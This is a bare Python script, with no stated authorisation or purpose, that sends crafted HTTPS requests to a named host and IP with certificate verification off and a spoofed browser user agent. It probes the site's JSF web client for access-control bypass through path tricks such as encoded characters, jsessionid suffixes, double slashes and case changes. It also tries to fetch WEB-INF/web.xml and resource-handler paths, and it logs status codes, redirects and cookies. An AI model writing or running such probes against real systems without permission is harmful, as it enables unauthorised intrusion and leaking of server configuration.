import socket, ssl

IP = '65.82.130.38'; HOST = 'sftp.storedvalue.com'

def req(path, method='GET', extra='', body=b'', tmo=6):
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((IP, 443), timeout=tmo)
    s = ctx.wrap_socket(raw, server_hostname=HOST); s.settimeout(tmo)
    h = (method + ' ' + path + ' HTTP/1.1\r\nHost: ' + HOST + '\r\n'
         'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36\r\n'
         'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n'
         'Accept-Language: en-US,en;q=0.9\r\nConnection: close\r\n' + extra + '\r\n')
    s.sendall(h.encode() + body)
    d = b''
    while True:
        try: c = s.recv(65536)
        except Exception: break
        if not c: break
        d += c
        if len(d) > 300000: break
    s.close()
    head, _, b = d.partition(b'\r\n\r\n')
    lines = head.split(b'\r\n')
    st = lines[0].decode('latin1') if lines else 'NONE'
    loc = ';'.join(l.decode('latin1')[:90] for l in lines if l.lower().startswith(b'location:'))
    cl = ';'.join(l.decode('latin1') for l in lines if l.lower().startswith(b'content-length:'))
    ck = ';'.join(l.decode('latin1')[:40] for l in lines if l.lower().startswith(b'set-cookie:'))
    return st, loc, cl, ck, b

items = [
    ('/', 'GET', '', b''),
    ('/webclient/', 'GET', '', b''),
    ('/webclient/Dashboard.xhtml', 'GET', '', b''),
    ('/webclient/Dashboard.xhtml', 'HEAD', '', b''),
    ('/webclient/Dashboard.xhtml', 'POST', '', b''),
    ('/webclient/index.xhtml', 'GET', '', b''),
    ('/webclient/login.xhtml', 'GET', '', b''),
    ('/webclient/login.jsf', 'GET', '', b''),
    ('/webclient/Dashboard.jsf', 'GET', '', b''),
    ('/webclient/index.jsf', 'GET', '', b''),
    ('/webclient/faces/index.xhtml', 'GET', '', b''),
    ('/webclient/Dashboard.xhtml;jsessionid=ABC123', 'GET', '', b''),
    ('/webclient/Dashboard.xhtml/', 'GET', '', b''),
    ('/webclient/Dashboard.xhtml?x=1', 'GET', '', b''),
    ('/webclient//Dashboard.xhtml', 'GET', '', b''),
    ('/webclient/Dashboard.XHTML', 'GET', '', b''),
    ('/webclient/Dashboard.xhtml%20', 'GET', '', b''),
    ('/webclient/%44ashboard.xhtml', 'GET', '', b''),
    ('/foo.xhtml', 'GET', '', b''),
    ('/webclient/WEB-INF/web.xml', 'GET', '', b''),
    ('/webclient/javax.faces.resource/primefaces.js.xhtml?ln=primefaces', 'GET', '', b''),
    ('/webclient/primefaces.js.xhtml', 'GET', '', b''),
]
for p, m, ex, bd in items:
    try:
        st, loc, cl, ck, b = req(p, m, ex, bd)
        print('%s %s -> %s %s %s body=%r' % (m, p, st[:60], cl, loc[:110], b[:100]))
    except Exception as e:
        print('%s %s ERR %s %s' % (m, p, type(e).__name__, str(e)[:60]))
